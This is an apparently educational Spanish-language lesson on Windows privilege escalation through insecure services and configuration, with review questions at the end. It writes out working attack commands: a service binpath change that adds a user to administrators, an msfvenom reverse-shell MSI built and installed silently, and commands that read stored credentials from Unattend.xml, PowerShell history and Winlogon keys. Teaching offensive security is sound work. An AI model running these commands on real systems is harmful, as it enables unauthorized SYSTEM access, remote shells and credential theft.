# ⚙️ Servicios y configuración insegura

<img src="../0-assets/02-servicios-windows.svg" alt="Servicios de Windows" width="100%">

---

## 🎯 Objetivos de aprendizaje

- Explotar rutas de servicio sin comillas
- Aprovechar permisos de servicio débiles
- Usar AlwaysInstallElevated
- Encontrar credenciales guardadas

---

## 📂 Rutas de servicio sin comillas (unquoted service path)

Si un servicio apunta a una ruta **con espacios y sin comillas**, Windows busca el ejecutable por partes:

```
C:\Program Files\Mi App\service.exe
Windows prueba:
  C:\Program.exe
  C:\Program Files\Mi.exe
  C:\Program Files\Mi App\service.exe
```

Si puedes **escribir** `C:\Program.exe` y el servicio corre como SYSTEM, tu binario se ejecuta como SYSTEM al reiniciar el servicio.

```cmd
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows"
```

---

## 🔑 Permisos de servicio débiles

Si tu usuario puede **modificar** la configuración de un servicio (`SERVICE_CHANGE_CONFIG`), cambias su binario:

```cmd
# Comprobar permisos con accesschk (Sysinternals)
accesschk.exe /accepteula -uwcqv usuario *
# Cambiar el binpath y reiniciar
sc config <servicio> binpath= "cmd /c net localgroup administradores usuario /add"
sc stop <servicio> & sc start <servicio>
```

**PowerUp** (`Invoke-AllChecks`) detecta estos servicios automáticamente.

---

## 📦 AlwaysInstallElevated

Si dos claves del registro están activas, **cualquier** `.msi` se instala como SYSTEM:

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

Si ambas valen `1`, generas un `.msi` malicioso (msfvenom, semana 13) y lo instalas:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f msi -o shell.msi
```

```cmd
msiexec /quiet /qn /i shell.msi
```

---

## 🔐 Credenciales guardadas

Windows guarda credenciales en muchos sitios:

```cmd
# Credenciales guardadas
cmdkey /list
# Archivos de respuesta de instalación
type C:\Windows\Panther\Unattend.xml
# Historial de PowerShell
type %APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
# Registro (claves de autologon)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

Busca también en configuraciones de apps, scripts, y el **gestor de credenciales**. Una contraseña de administrador guardada es escalada directa.

---

## ✅ Comprueba que entendiste

1. ¿Cómo explotas una ruta de servicio sin comillas?
2. ¿Qué permiso de servicio te deja cambiar su binario?
3. ¿Qué hace AlwaysInstallElevated y cómo lo abusas?

[← Fundamentos](01-fundamentos-windows.md) · [Siguiente: Tokens y UAC →](03-tokens-uac.md)